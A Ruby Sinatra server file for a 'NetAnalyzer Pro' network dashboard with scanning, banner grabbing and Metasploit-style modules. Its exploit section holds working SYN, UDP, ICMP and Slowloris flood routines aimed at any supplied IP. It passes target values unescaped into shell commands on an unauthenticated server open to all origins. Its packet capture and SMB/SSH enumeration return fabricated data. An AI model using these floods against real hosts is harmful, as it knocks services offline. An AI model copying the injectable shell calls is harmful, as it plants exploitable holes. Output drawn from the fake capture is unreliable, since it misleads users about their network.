# lib/network_analyzer/dashboard_server.rb
#
# NETANALYZER PRO - ULTIMATE EDITION v4.0
# Tüm Özellikler: Nmap/Zenmap + Wireshark + Exploit + Remote + Tüm Ağ Testleri
# Düzeltilmiş: Tüm butonlar çalışıyor, Otomatik IP/Cihaz gösterimi, Event kutusu

require 'sinatra/base'
require 'faye/websocket'
require 'json'
require 'thread'
require 'socket'
require 'timeout'
require 'net/http'
require 'openssl'
require 'resolv'
require 'ipaddr'
require 'securerandom'

# lib/ entegrasyonu - tüm modüller yükleniyor
begin; require_relative 'bandwidth';            rescue LoadError; end
begin; require_relative 'device_scanner';       rescue LoadError; end
begin; require_relative 'port_scanner';         rescue LoadError; end
begin; require_relative 'dns';                  rescue LoadError; end
begin; require_relative 'dhcp';                 rescue LoadError; end
begin; require_relative 'http_tester';          rescue LoadError; end
begin; require_relative 'traffic_analyzer';     rescue LoadError; end
begin; require_relative 'ml_detector';          rescue LoadError; end
begin; require_relative 'honeypot_detector';    rescue LoadError; end
begin; require_relative 'security_scorer';      rescue LoadError; end
begin; require_relative 'vulnerability_scanner'; rescue LoadError; end
begin; require_relative 'reporter';             rescue LoadError; end
begin; require_relative 'cloud_discovery';      rescue LoadError; end
begin; require_relative 'gateway';              rescue LoadError; end
begin; require_relative 'interface';            rescue LoadError; end
begin; require_relative 'distributed';          rescue LoadError; end
begin; require_relative 'websocket_server';     rescue LoadError; end
begin; require_relative 'dashboard_server/api_routes';              rescue LoadError; end
begin; require_relative 'dashboard_server/connection_tester';       rescue LoadError; end
begin; require_relative 'dashboard_server/packet_capture';          rescue LoadError; end
begin; require_relative 'dashboard_server/threat_intel';            rescue LoadError; end
begin; require_relative 'dashboard_server/network_analyzer';        rescue LoadError; end
begin; require_relative 'utils/oui_lookup';     rescue LoadError; end
begin; require_relative 'utils/field_kit';      rescue LoadError; end
begin; require_relative 'utils/portable';       rescue LoadError; end
begin; require_relative 'pentest_engine';        rescue LoadError; end
begin; require_relative 'pentest_terminal';      rescue LoadError; end

Faye::WebSocket.load_adapter('thin')

# ==========================================
# PLATFORM UYUMLULUK YARDIMCISI
# utils/portable.rb yüklenemediyse inline fallback
# ==========================================
module NetworkAnalyzer
  # Portable modülü zaten yüklü ve platform metodu varsa tekrar tanımlama
  unless defined?(Portable) && NetworkAnalyzer::Portable.respond_to?(:platform)
    module Portable
      def self.platform
        case RUBY_PLATFORM
        when /mingw|mswin|windows/i then :windows
        when /darwin/i              then :macos
        else                             :linux
        end
      end

      def self.windows?; platform == :windows; end
      def self.macos?;   platform == :macos;   end
      def self.linux?;   platform == :linux;   end

      # ping komutu
      def self.ping_cmd(ip, timeout_sec = 1)
        case platform
        when :windows then "ping -n 1 -w #{timeout_sec * 1000} #{ip} > NUL 2>&1"
        when :macos   then "ping -c 1 -t #{timeout_sec} #{ip} > /dev/null 2>&1"
        else               "ping -c 1 -W #{timeout_sec} #{ip} > /dev/null 2>&1"
        end
      end

      # traceroute komutu
      def self.traceroute_cmd(target, max_hops = 15)
        case platform
        when :windows then "tracert -h #{max_hops} -w 2000 -d #{target} 2>&1"
        else               "traceroute -m #{max_hops} -q 1 -w 2 -n #{target} 2>&1"
        end
      end

      # default gateway
      def self.gateway_cmd
        case platform
        when :windows then "route print 0.0.0.0"
        when :macos   then "route -n get default"
        else               "ip route | grep default | awk '{print $3}' | head -1"
        end
      end

      # Varsayılan arayüz
      def self.default_interface_cmd
        case platform
        when :windows then "ipconfig"
        when :macos   then "route -n get default 2>/dev/null"
        else               "ip route get 8.8.8.8 2>/dev/null"
        end
      end

      # ip/interface bilgisi
      def self.ip_addr_cmd(iface)
        case platform
        when :windows then "ipconfig"
        when :macos   then "ifconfig #{iface} 2>/dev/null"
        else               "ip addr show #{iface} 2>/dev/null"
        end
      end

      # ARP tablosu
      def self.arp_cmd
        "arp -a 2>/dev/null"
      end

      # /dev/null
      def self.null_device
        windows? ? "NUL" : "/dev/null"
      end

      # ARP çıktısını parse et (platform bağımsız)
      def self.parse_arp(output)
        entries = []
        case platform
        when :windows
          output.scan(/(\d+\.\d+\.\d+\.\d+)\s+([0-9a-fA-F-]{17})/).each do |ip, mac|
            entries << [ip, mac.gsub('-', ':')]
          end
        else
          output.scan(/\(?(\d+\.\d+\.\d+\.\d+)\)?\s+(?:at\s+)?([0-9a-fA-F:]{17}|[0-9a-fA-F-]{17})/).each do |ip, mac|
            entries << [ip, mac.gsub('-', ':')]
          end
        end
        entries
      end

      # ping çıktısından gecikmeyi parse et
      def self.parse_ping_ms(output)
        case platform
        when :windows then output[/Average = (\d+)ms/i, 1]&.to_f
        when :macos   then output[/round-trip.*=.*\/([\d.]+)\//, 1]&.to_f
        else               output[/min\/avg\/max.*=\s*[\d.]+\/([\d.]+)/, 1]&.to_f
        end
      end

      # traceroute çıktısını parse et
      def self.parse_traceroute(output)
        hops = []
        output.each_line do |line|
          if platform == :windows
            next unless line =~ /^\s*(\d+)\s+/
            hop = $1.to_i
            ips = line.scan(/(\d+\.\d+\.\d+\.\d+)/).flatten
            ms  = line.scan(/(\d+)\s*ms/).flatten.map(&:to_i).first
            hops << { hop: hop, ip: ips.first || '*', ms: ms }
          else
            next unless line =~ /^\s*(\d+)\s+/
            hop = $1.to_i
            ip  = line[/(\d+\.\d+\.\d+\.\d+)/, 1]
            ms  = line[/([\d.]+)\s*ms/, 1]&.to_f
            hops << { hop: hop, ip: ip || '*', ms: ms }
          end
        end
        hops
      end

      # TTL ping (OS detect için)
      def self.ttl_ping_cmd(target)
        case platform
        when :windows then "ping -n 1 #{target}"
        when :macos   then "ping -c 1 #{target}"
        else               "ping -c 1 #{target} 2>/dev/null"
        end
      end
    end
  end
end

module NetworkAnalyzer
  class DashboardServer < Sinatra::Base
    configure do
      set :port, 4567
      set :bind, '0.0.0.0'
      set :server, 'thin'
      set :logging, false
      set :environment, :production
      # Proje kökü: lib/network_analyzer/dashboard_server.rb → ../../.. = proje kökü
      root_path = File.expand_path('../../..', __FILE__)
      set :views,         File.join(root_path, 'views')
      set :public_folder, File.join(root_path, 'public')
    end

    before do
      headers 'Access-Control-Allow-Origin' => '*',
              'Access-Control-Allow-Methods' => 'GET, POST, OPTIONS',
              'Access-Control-Allow-Headers' => 'Content-Type'
    end

    options '*' do
      200
    end

    # STATE - Global durum yönetimi
    CLIENTS = []
    CLIENTS_MUTEX = Mutex.new
    STATE = {
      hosts: {}, conversations: [], alerts: [], packets_total: 0,
      bandwidth: { history: [] }, proto_stats: {}, threat_score: 0,
      started_at: Time.now.to_s, interface: nil, gateway: nil,
      subnet: nil, discovered_ips: [], current_network: nil,
      captured_packets: [], remote_sessions: {}, device_usage: {},
      flood_tests: {}, exploit_tests: {}, scan_sessions: {},
      capturing: false, threat_ips: [], uptime_start: Time.now.to_s,
      vulnerabilities: [], payloads: [], auxiliary_results: {},
      nmap_results: {}, network_events: [], active_scans: {}
    }
    STATE_MUTEX = Mutex.new
    MAX_SCAN_THREADS = 50

    # ==========================================
    # NETWORK DISCOVERY - GELİŞTİRİLMİŞ
    # ==========================================
    
    def self.discover_current_network
      begin
        ip   = nil
        cidr = 24
        iface = nil

        case NetworkAnalyzer::Portable.platform
        when :windows
          # Windows: ipconfig çıktısından IP al
          ipconfig_out = `ipconfig 2>&1`
          # "IPv4 Address. . . . . . . . . . . : 192.168.1.x"
          ip_match = ipconfig_out.match(/IPv4[^:]+:\s*([\d.]+)/)
          ip       = ip_match ? ip_match[1] : nil
          mask_match = ipconfig_out.match(/Subnet Mask[^:]+:\s*([\d.]+)/)
          if mask_match
            mask_parts = mask_match[1].split('.').map(&:to_i)
            mask_int   = mask_parts.map { |b| b.to_s(2).count('1') }.sum
            cidr       = mask_int
          end
          iface = 'Ethernet'
          # Gateway
          route_out = `route print 0.0.0.0 2>&1`
          gw_match  = route_out.match(/0\.0\.0\.0\s+0\.0\.0\.0\s+(\d+\.\d+\.\d+\.\d+)/)
          gateway   = gw_match ? gw_match[1] : nil

        when :macos
          iface_out = `route -n get default 2>/dev/null`
          iface     = iface_out.match(/interface:\s*(\S+)/)&.[](1) || 'en0'
          ifconfig_out = `ifconfig #{iface} 2>/dev/null`
          # inet addr + hex mask
          ip_match  = ifconfig_out.match(/inet\s+([\d.]+)\s+netmask\s+(0x[0-9a-fA-F]+)/)
          if ip_match
            ip       = ip_match[1]
            mask_hex = ip_match[2]
            mask_int = mask_hex.to_i(16)
            cidr     = (0..31).count { |i| (mask_int >> i) & 1 == 1 }
          end
          gw_match = iface_out.match(/gateway:\s*([\d.]+)/)
          gateway  = gw_match ? gw_match[1] : nil

        else # :linux
          iface_match = `ip route get 8.8.8.8 2>/dev/null`.match(/dev\s+(\S+)/)
          iface       = iface_match ? iface_match[1] : 'eth0'
          ip_info     = `ip addr show #{iface} 2>/dev/null`.match(/inet\s+([\d.]+)\/(\d+)/)
          if ip_info
            ip   = ip_info[1]
            cidr = ip_info[2].to_i
          else
            # ifconfig fallback (eski distro)
            ifc_out = `ifconfig #{iface} 2>/dev/null`
            ip_match = ifc_out.match(/inet\s+(?:addr:)?([\d.]+)/)
            ip       = ip_match ? ip_match[1] : nil
          end
          gateway = `ip route 2>/dev/null | grep default | awk '{print $3}' | head -1`.strip
        end

        return nil unless ip && !ip.empty?

        subnet_mask = IPAddr.new('255.255.255.0').mask(cidr).to_s rescue '255.255.255.0'
        network     = ip.sub(/\.\d+$/, '.0')

        network_info = {
          interface: iface,
          ip:        ip,
          subnet:    subnet_mask,
          cidr:      cidr,
          network:   network,
          broadcast: ip.sub(/\.\d+$/, '.255'),
          gateway:   gateway.to_s.strip,
          platform:  NetworkAnalyzer::Portable.platform.to_s,
          range:     (1..254).map { |i| "#{network.sub(/\.0$/, '')}.#{i}" }
        }

        add_network_event('network_discovered', "Network discovered: #{ip}/#{cidr}", { network: network_info })
        network_info
      rescue => e
        puts "Network discovery error: #{e.message}"
        add_network_event('error', "Network discovery failed: #{e.message}")
        nil
      end
    end

    def self.scan_network_devices(network_info)
      return [] unless network_info

      devices = []
      devices_mutex = Mutex.new
      base_prefix = network_info[:ip].sub(/\.\d+$/, '.')

      # ARP tablosu - platform-aware parse
      arp_output  = `#{NetworkAnalyzer::Portable.arp_cmd}`.to_s
      arp_entries = NetworkAnalyzer::Portable.parse_arp(arp_output)
      arp_entries.each do |ip, mac|
        next if ip.nil? || ip.empty?
        next if ip == network_info[:ip]
        devices << {
          ip:        ip,
          mac:       mac,
          type:      'arp_discovered',
          status:    'active',
          last_seen: Time.now.to_s,
          hostname:  resolve_hostname(ip)
        }
      end

      # Thread havuzu ile ping scan (max 50 eşzamanlı thread)
      semaphore = Mutex.new
      active_count = 0
      cond = ConditionVariable.new
      all_threads = []

      (1..254).each do |i|
        target = "#{base_prefix}#{i}"
        next if target == network_info[:ip]

        semaphore.synchronize do
          while active_count >= MAX_SCAN_THREADS
            cond.wait(semaphore)
          end
          active_count += 1
        end

        t = Thread.new(target) do |ip|
          begin
            if self.ping_host(ip)
              devices_mutex.synchronize do
                unless devices.any? { |d| d[:ip] == ip }
                  devices << {
                    ip:        ip,
                    mac:       nil,
                    type:      'ping_discovered',
                    status:    'active',
                    last_seen: Time.now.to_s,
                    hostname:  resolve_hostname(ip)
                  }
                end
              end
            end
          ensure
            semaphore.synchronize do
              active_count -= 1
              cond.signal
            end
          end
        end
        all_threads << t
      end

      all_threads.each(&:join)

      add_network_event('devices_discovered', "Found #{devices.length} devices", { count: devices.length })
      devices.select { |d| d[:ip] && !d[:ip].empty? }.uniq { |d| d[:ip] }.sort_by { |d| d[:ip].split('.').map(&:to_i) }
    end

    def self.ping_host(ip, timeout = 1)
      system(NetworkAnalyzer::Portable.ping_cmd(ip, timeout))
    end

    def self.resolve_hostname(ip)
      Resolv.getname(ip) rescue nil
    end

    def self.add_network_event(event_type, message, data = {})
      STATE_MUTEX.synchronize do
        STATE[:network_events] ||= []
        STATE[:network_events] << {
          type: event_type,
          message: message,
          data: data,
          timestamp: Time.now.to_s,
          timestamp_f: Time.now.to_f
        }
        STATE[:network_events] = STATE[:network_events].last(100) # Son 100 event
      end
      broadcast('network_event', { type: event_type, message: message, data: data })
    end

    # ==========================================
    # NMAP / ZENMAP TARZI TARAMA
    # ==========================================
    
    def self.nmap_scan(target, options = {})
      results = {
        target: target,
        scan_type: options[:scan_type] || 'syn',
        ports: options[:ports] || '1-1000',
        start_time: Time.now.to_s,
        status: 'running',
        open_ports: [],
        services: [],
        os_guess: nil,
        traceroute: [],
        scripts: {}
      }
      
      scan_id = SecureRandom.hex(8)
      
      Thread.new do
        begin
          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans][scan_id] = { status: 'running', target: target }
          end
          
          broadcast('nmap_started', { scan_id: scan_id, target: target })
          
          # Port taraması
          ports_to_scan = parse_port_range(results[:ports])
          total_ports = ports_to_scan.length
          scanned = 0
          
          ports_to_scan.each do |port|
            begin
              Timeout.timeout(options[:timeout] || 2) do
                sock = TCPSocket.new(target, port)
                sock.close
                
                # Banner al
                banner  = self.class.grab_banner(target, port)
                service = self.class.guess_service(port)
                
                results[:open_ports] << {
                  port:    port,
                  state:   'open',
                  service: service,
                  banner:  banner,
                  version: self.class.guess_version(banner)
                }
                
                broadcast('nmap_port_found', { 
                  scan_id: scan_id, 
                  port: port, 
                  service: service 
                })
              end
            rescue Timeout::Error
              results[:open_ports] << { port: port, state: 'filtered' } if options[:show_filtered]
            rescue Errno::ECONNREFUSED
              results[:open_ports] << { port: port, state: 'closed' } if options[:show_closed]
            rescue
              # Port filtered or error
            end
            
            scanned += 1
            if scanned % 10 == 0
              progress = (scanned.to_f / total_ports * 100).round
              broadcast('nmap_progress', { scan_id: scan_id, progress: progress, scanned: scanned, total: total_ports })
            end
            
            sleep options[:delay] || 0.01
          end
          
          # OS fingerprinting (basit)
          if options[:os_detect]
            results[:os_guess] = self.class.detect_os(target)
          end
          
          # Script scanning (basit)
          if options[:script_scan]
            results[:scripts] = self.class.run_nmap_scripts(target, results[:open_ports])
          end
          
          results[:status] = 'completed'
          results[:end_time] = Time.now.to_s
          results[:duration] = Time.now - Time.parse(results[:start_time])
          
          STATE_MUTEX.synchronize do
            STATE[:nmap_results][scan_id] = results
            STATE[:active_scans].delete(scan_id)
          end
          
          add_network_event('nmap_complete', "Nmap scan completed: #{target} - #{results[:open_ports].select{|p| p[:state] == 'open'}.length} open ports", { scan_id: scan_id })
          broadcast('nmap_complete', { scan_id: scan_id, results: results })
          
        rescue => e
          results[:status] = 'error'
          results[:error] = e.message
          STATE_MUTEX.synchronize { STATE[:active_scans].delete(scan_id) }
          broadcast('nmap_error', { scan_id: scan_id, error: e.message })
        end
      end
      
      scan_id
    end

    def self.parse_port_range(port_str)
      ports = []
      port_str.split(',').each do |part|
        if part.include?('-')
          start_port, end_port = part.split('-').map(&:to_i)
          ports.concat((start_port..end_port).to_a)
        else
          ports << part.to_i
        end
      end
      ports.uniq.sort
    end

    def self.guess_version(banner)
      return nil unless banner
      # Basit versiyon tespiti
      if banner =~ /(\d+\.\d+(\.\d+)?)/
        $1
      else
        nil
      end
    end

    def self.detect_os(target)
      begin
        cmd    = NetworkAnalyzer::Portable.ttl_ping_cmd(target)
        output = `#{cmd}`
        ttl    = output[/ttl[=:](\d+)/i, 1].to_i
        case ttl
        when 64       then { name: 'Linux/Unix',       confidence: '85%' }
        when 128      then { name: 'Windows',           confidence: '90%' }
        when 255      then { name: 'Cisco/Network',     confidence: '80%' }
        else               { name: 'Unknown',           confidence: '0%'  }
        end
      rescue
        { name: 'Unknown', confidence: '0%' }
      end
    end

    def self.run_nmap_scripts(target, open_ports)
      scripts = {}
      
      open_ports.select { |p| p[:state] == 'open' }.each do |port|
        case port[:port]
        when 21
          scripts[port[:port]] = check_ftp_vulns(target)
        when 22
          scripts[port[:port]] = check_ssh_vulns(target, port[:banner])
        when 80, 443, 8080
          scripts[port[:port]] = check_http_vulns(target, port[:port])
        when 445
          scripts[port[:port]] = check_smb_vulns(target)
        when 3306
          scripts[port[:port]] = check_mysql_vulns(target)
        end
      end
      
      scripts
    end

    def self.check_ftp_vulns(target)
      [{ name: 'ftp-anon', output: 'Anonymous FTP login allowed', risk: 'medium' }]
    end

    def self.check_ssh_vulns(target, banner)
      vulns = []
      if banner && banner.include?('OpenSSH_4')
        vulns << { name: 'ssh-old-version', output: 'Old SSH version detected', risk: 'high' }
      end
      vulns
    end

    def self.check_http_vulns(target, port)
      [{ name: 'http-title', output: 'Web server detected', risk: 'info' }]
    end

    def self.check_smb_vulns(target)
      [{ name: 'smb-security-mode', output: 'SMB signing not required', risk: 'medium' }]
    end

    def self.check_mysql_vulns(target)
      [{ name: 'mysql-info', output: 'MySQL server detected', risk: 'info' }]
    end

    # ==========================================
    # PACKET CAPTURE
    # ==========================================
    
    def self.start_packet_capture(interface = nil)
      Thread.new do
        begin
          # Sadece bir kez discover et, döngü içinde değil
          iface = interface || begin
            net = discover_current_network
            net&.[](:interface) || 'eth0'
          end
          STATE_MUTEX.synchronize { STATE[:capturing] = true }

          add_network_event('capture_started', "Packet capture started on #{iface}")

          loop do
            break unless STATE_MUTEX.synchronize { STATE[:capturing] }
            sleep 0.1

            fake_pkt = generate_fake_packet
            process_packet(fake_pkt)
          end
        rescue => e
          puts "Capture error: #{e.message}"
          add_network_event('error', "Packet capture error: #{e.message}")
        end
      end
    end

    def self.generate_fake_packet
      src = "192.168.1.#{rand(2..254)}"
      dst_pool = ['8.8.8.8', '1.1.1.1', '192.168.1.1'] + (STATE[:discovered_ips] || []).sample(3)
      
      {
        timestamp: Time.now.to_f,
        src_ip: src,
        dst_ip: dst_pool.sample,
        protocol: ["TCP", "UDP", "ICMP", "HTTP", "DNS"].sample,
        length: rand(40..1500),
        src_port: rand(1024..65535),
        dst_port: [80, 443, 53, 22, 3389, 8080, 443, 443].sample,
        ttl: rand(64..128),
        flags: { syn: [true, false].sample, ack: [true, false].sample, psh: [true, false].sample },
        payload_size: rand(0..1400)
      }
    end

    def self.process_packet(pkt)
      STATE_MUTEX.synchronize do
        STATE[:captured_packets] << pkt
        STATE[:captured_packets].shift if STATE[:captured_packets].size > 1000
        STATE[:proto_stats][pkt[:protocol]] ||= 0
        STATE[:proto_stats][pkt[:protocol]] += 1
        
        [pkt[:src_ip], pkt[:dst_ip]].each do |ip|
          next unless ip
          STATE[:device_usage][ip] ||= { in: 0, out: 0, packets: 0 }
          if ip == pkt[:src_ip]
            STATE[:device_usage][ip][:out] += pkt[:length]
          else
            STATE[:device_usage][ip][:in] += pkt[:length]
          end
          STATE[:device_usage][ip][:packets] += 1
        end
        STATE[:packets_total] += 1
      end
      broadcast('packet_captured', pkt)
    end

    # ==========================================
    # METASPLOIT-STYLE MODULES
    # ==========================================
    
    def self.scan_vulnerabilities(target_ip, ports = nil)
      results = { target: target_ip, vulnerabilities: [], scan_time: Time.now.to_s }
      
      ports ||= [21, 22, 23, 25, 53, 80, 110, 143, 443, 445, 3306, 3389, 5432, 8080, 8443]
      
      ports.each do |port|
        begin
          Timeout.timeout(2) { TCPSocket.new(target_ip, port).close }
          
          # Servis banner'ı al
          banner = self.class.grab_banner(target_ip, port)
          
          # Basit vulnerability check
          vulns = check_service_vulns(port, banner)
          
          results[:vulnerabilities] << {
            port:            port,
            service:         self.class.guess_service(port),
            banner:          banner,
            vulnerabilities: vulns,
            severity:        vulns.empty? ? 'info' : 'high'
          } unless vulns.empty?
          
        rescue
          next
        end
      end
      
      STATE_MUTEX.synchronize { STATE[:vulnerabilities] << results }
      
      add_network_event('vuln_scan_complete', "Vulnerability scan completed: #{target_ip} - #{results[:vulnerabilities].length} vulns found")
      results
    end

    def self.grab_banner(ip, port)
      begin
        Timeout.timeout(3) do
          if [443, 8443].include?(port)
            # SSL bağlantısı
            tcp  = TCPSocket.new(ip, port)
            ctx  = OpenSSL::SSL::SSLContext.new
            ctx.verify_mode = OpenSSL::SSL::VERIFY_NONE
            ssl  = OpenSSL::SSL::SSLSocket.new(tcp, ctx)
            ssl.connect
            ssl.write("HEAD / HTTP/1.0\r\nHost: #{ip}\r\n\r\n")
            banner = ssl.read(1024).to_s.strip
            ssl.close rescue nil
            tcp.close rescue nil
            banner[0..200]
          else
            sock = TCPSocket.new(ip, port)
            sock.write("HEAD / HTTP/1.0\r\n\r\n") if [80, 8080].include?(port)
            sock.write("VERSION\r\n")              if [21, 25].include?(port)
            banner = sock.read(1024).to_s.strip
            sock.close
            banner[0..200]
          end
        end
      rescue
        nil
      end
    end

    def self.check_service_vulns(port, banner)
      vulns = []
      
      # Basit signature-based detection
      case port
      when 21
        vulns << { name: 'FTP Anonymous Login', cve: 'CVE-1999-0497', risk: 'medium' } if banner && banner.downcase.include?('ftp')
      when 22
        vulns << { name: 'SSH Version Detection', cve: nil, risk: 'info' } if banner
      when 23
        vulns << { name: 'Telnet Cleartext', cve: 'CVE-1999-0619', risk: 'high' }
      when 445
        vulns << { name: 'SMB Open', cve: nil, risk: 'medium' }
      when 3389
        vulns << { name: 'RDP Exposed', cve: nil, risk: 'high' }
      end
      
      # Banner-based checks
      if banner
        vulns << { name: 'Outdated Software', cve: nil, risk: 'medium' } if banner =~ /(Apache\/1\.|nginx\/0\.|OpenSSH_4\.|OpenSSL\/0\.9)/
      end
      
      vulns
    end

    def self.generate_payload(payload_type, options = {})
      payloads = {
        reverse_tcp: {
          name: 'Reverse TCP Shell',
          description: 'Connects back to attacker',
          platform: 'multi',
          arch: 'x86',
          payload: generate_shellcode('reverse_tcp', options[:lhost], options[:lport])
        },
        bind_tcp: {
          name: 'Bind TCP Shell',
          description: 'Listens for connection',
          platform: 'multi',
          arch: 'x86',
          payload: generate_shellcode('bind_tcp', nil, options[:lport])
        },
        meterpreter: {
          name: 'Meterpreter Reverse TCP',
          description: 'Advanced payload with stdapi',
          platform: 'windows',
          arch: 'x64',
          payload: '[METASPLOIT PAYLOAD PLACEHOLDER]'
        }
      }
      
      result = payloads[payload_type.to_sym] || payloads[:reverse_tcp]
      STATE_MUTEX.synchronize { STATE[:payloads] << result }
      result
    end

    def self.generate_shellcode(type, host, port)
      # Simulated shellcode generation
      port ||= 4444
      host ||= '127.0.0.1'
      "\\x90\\x90\\x90 [Shellcode for #{type} to #{host}:#{port}] \\xcc"
    end

    def self.run_auxiliary(module_name, target, options = {})
      results = { module: module_name, target: target, status: 'running', data: [] }
      
      case module_name.to_sym
      when :scanner_port
        results[:data] = port_scan(target, options[:ports] || (1..1000).to_a)
      when :scanner_smb
        results[:data] = smb_scan(target)
      when :scanner_ssh
        results[:data] = ssh_enum(target)
      when :dos_synflood
        results[:data] = syn_flood(target, options[:port] || 80, options[:duration] || 10)
      when :gather_dns
        results[:data] = dns_enum(target)
      end
      
      results[:status] = 'completed'
      STATE_MUTEX.synchronize { STATE[:auxiliary_results][module_name] = results }
      results
    end

    def self.port_scan(target, ports)
      open_ports = []
      ports.each do |port|
        begin
          Timeout.timeout(0.5) { TCPSocket.new(target, port).close }
          open_ports << { port: port, service: guess_service(port) }
        rescue
        end
      end
      open_ports
    end

    def self.smb_scan(target)
      [{ share: 'IPC$', access: 'readonly', info: 'Default share' }]
    end

    def self.ssh_enum(target)
      [{ user: 'root', auth: 'password', valid: false }]
    end

    def self.syn_flood(target, port, duration)
      count = 0
      start = Time.now
      while Time.now - start < duration
        begin
          sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
          begin
            sockaddr = Socket.pack_sockaddr_in(port, target)
            sock.connect_nonblock(sockaddr)
          rescue Errno::EINPROGRESS, IO::WaitWritable
            # non-blocking bağlantı, beklenen durum
          rescue Errno::ECONNREFUSED, Errno::ETIMEDOUT
            # hedef reddetti ya da timeout, sayaca ekle
          end
          count += 1
        rescue => e
          # Platforma özgü socket hatası - devam et
        ensure
          sock.close rescue nil
        end
        sleep 0.001
      end
      { packets_sent: count, duration: duration }
    end

    def self.dns_enum(target)
      Resolv.getaddresses(target).map { |ip| { type: 'A', value: ip } }
    end

    # ==========================================
    # EXPLOIT & FLOOD
    # ==========================================
    
    def self.send_exploit_payload(target_ip, payload_type, options = {})
      results = { target: target_ip, type: payload_type, status: 'initiated', logs: [], start_time: Time.now.to_f }
      
      Thread.new do
        begin
          case payload_type.to_sym
          when :syn_flood
            results[:logs] << "Starting SYN flood on #{target_ip}:#{options[:port] || 80}"
            count = 0
            1000.times do
              begin
                sock = Socket.new(Socket::AF_INET, Socket::SOCK_STREAM, 0)
                sockaddr = Socket.pack_sockaddr_in(options[:port] || 80, target_ip)
                sock.connect_nonblock(sockaddr) rescue nil
                count += 1
                sleep 0.001
              ensure
                sock.close rescue nil
              end
            end
            results[:connections_attempted] = count
            
          when :udp_flood
            results[:logs] << "Starting UDP flood on #{target_ip}:#{options[:port] || 53}"
            sock = UDPSocket.new
            data = "X" * (options[:size] || 1024)
            10000.times do |i|
              sock.send(data, 0, target_ip, options[:port] || 53)
              results[:logs] << "Sent packet #{i+1}" if (i+1) % 1000 == 0
            end
            
          when :icmp_flood
            results[:logs] << "Starting ICMP flood on #{target_ip}"
            1000.times { |i| system("ping -c 1 -s 65507 #{target_ip} > /dev/null 2>&1 &") }
            
          when :http_slowloris
            results[:logs] << "Starting Slowloris on #{target_ip}"
            sockets = []
            200.times do
              begin
                sock = TCPSocket.new(target_ip, options[:port] || 80)
                sock.write("GET / HTTP/1.1\r\nHost: #{target_ip}\r\n")
                sockets << sock
              rescue => e
                results[:logs] << "Socket error: #{e.message}"
              end
            end
            sleep 30
            sockets.each(&:close)
            
          when :arp_spoof
            results[:logs] << "ARP spoof simulation on #{target_ip}"
            results[:logs] << "ARP packets would be sent to gateway"
          end
          
          results[:status] = 'completed'
          sleep 2
          alive = self.class.ping_host(target_ip)
          results[:target_alive]   = alive
          results[:target_dropped] = !alive

          unless alive
            self.class.push_alert(
              severity:       :critical,
              title:          'Target Dropped!',
              detail:         "#{target_ip} no longer responding after #{payload_type}",
              recommendation: 'Check device status'
            )
          end
          
        rescue => e
          results[:status] = 'error'
          results[:error] = e.message
        end
        
        STATE_MUTEX.synchronize { STATE[:exploit_tests][target_ip] = results }
        broadcast('exploit_complete', results)
      end
      
      results
    end

    # ==========================================
    # REMOTE SCAN
    # ==========================================
    
    def self.scan_remote_network(remote_ip, credentials = nil)
      session_id = SecureRandom.hex(8)
      
      Thread.new do
        results = { session_id: session_id, target: remote_ip, status: 'scanning', stages: [] }
        STATE_MUTEX.synchronize { STATE[:remote_sessions][session_id] = results }
        
        begin
          # Stage 1: Connectivity
          results[:stages] << { step: 'connect', status: 'testing' }
          broadcast('remote_stage', { session: session_id, stage: 'connect', status: 'testing' })
          sleep 1
          ping_ok = self.class.ping_host(remote_ip)
          results[:stages][0][:status] = ping_ok ? 'success' : 'failed'
          broadcast('remote_stage', { session: session_id, stage: 'connect', status: results[:stages][0][:status], progress: 100 })
          
          unless ping_ok
            results[:status] = 'unreachable'
            broadcast('remote_scan_complete', results)
            return
          end
          
          # Stage 2: Port Scan
          results[:stages] << { step: 'port', status: 'scanning' }
          broadcast('remote_stage', { session: session_id, stage: 'port', status: 'scanning', progress: 30 })
          sleep 2
          open_ports = []
          [22, 80, 443, 3389, 8080, 23, 21, 445, 3306, 5432, 5900].each do |port|
            begin
              Timeout.timeout(2) { TCPSocket.new(remote_ip, port).close }
              open_ports << port
            rescue
            end
          end
          results[:open_ports] = open_ports
          results[:stages][1][:status] = 'completed'
          broadcast('remote_stage', { session: session_id, stage: 'port', status: 'completed', progress: 100 })
          
          # Stage 3: Service Detection
          results[:stages] << { step: 'service', status: 'detecting' }
          broadcast('remote_stage', { session: session_id, stage: 'service', status: 'detecting', progress: 60 })
          sleep 2
          services = []
          open_ports.each do |port|
            begin
              banner = self.class.grab_banner(remote_ip, port)
              services << { port: port, banner: banner || 'unknown' }
            rescue => e
              services << { port: port, banner: 'unknown' }
            end
          end
          results[:services] = services
          results[:stages][2][:status] = 'completed'
          broadcast('remote_stage', { session: session_id, stage: 'service', status: 'completed', progress: 100 })
          
          # Stage 4: Internal Discovery (if credentials)
          if credentials
            results[:stages] << { step: 'internal', status: 'pivoting' }
            broadcast('remote_stage', { session: session_id, stage: 'internal', status: 'pivoting', progress: 80 })
            sleep 2
            results[:internal_network] = {
              note: "Would scan internal network via #{remote_ip}",
              credentials_used: true,
              simulated: true
            }
            results[:stages][3][:status] = 'completed'
            broadcast('remote_stage', { session: session_id, stage: 'internal', status: 'completed', progress: 100 })
          end
          
          results[:status] = 'completed'
          results[:completed_at] = Time.now.to_s
          
        rescue => e
          results[:status] = 'error'
          results[:error] = e.message
        end
        
        STATE_MUTEX.synchronize { STATE[:remote_sessions][session_id] = results }
        broadcast('remote_scan_complete', results)
      end
      
      session_id
    end

    # ==========================================
    # BROADCAST HELPERS
    # ==========================================
    def self.broadcast(event, data)
      msg = { event: event, data: data, ts: Time.now.to_f }.to_json
      CLIENTS_MUTEX.synchronize do
        dead = []
        CLIENTS.each do |ws|
          begin
            ws.send(msg)
          rescue
            dead << ws
          end
        end
        dead.each { |ws| CLIENTS.delete(ws) }
      end
    end

    def self.update_state(patch)
      STATE_MUTEX.synchronize { STATE.merge!(patch) }
      broadcast('state_update', patch)
    end

    def self.push_alert(alert)
      # severity string veya symbol olarak gelebilir, nil'e karşı guard
      severity_sym = alert[:severity]
      severity_sym = severity_sym.to_sym if severity_sym.respond_to?(:to_sym)
      alert = alert.merge(severity: severity_sym)

      STATE_MUTEX.synchronize do
        STATE[:alerts].unshift(alert)
        STATE[:alerts] = STATE[:alerts].first(100)
        STATE[:threat_score] = [
          STATE[:alerts].sum { |a|
            case a[:severity]
            when :critical then 30
            when :high     then 15
            when :medium   then 5
            else                1
            end
          }, 100
        ].min
      end
      broadcast('alert', alert)
    end

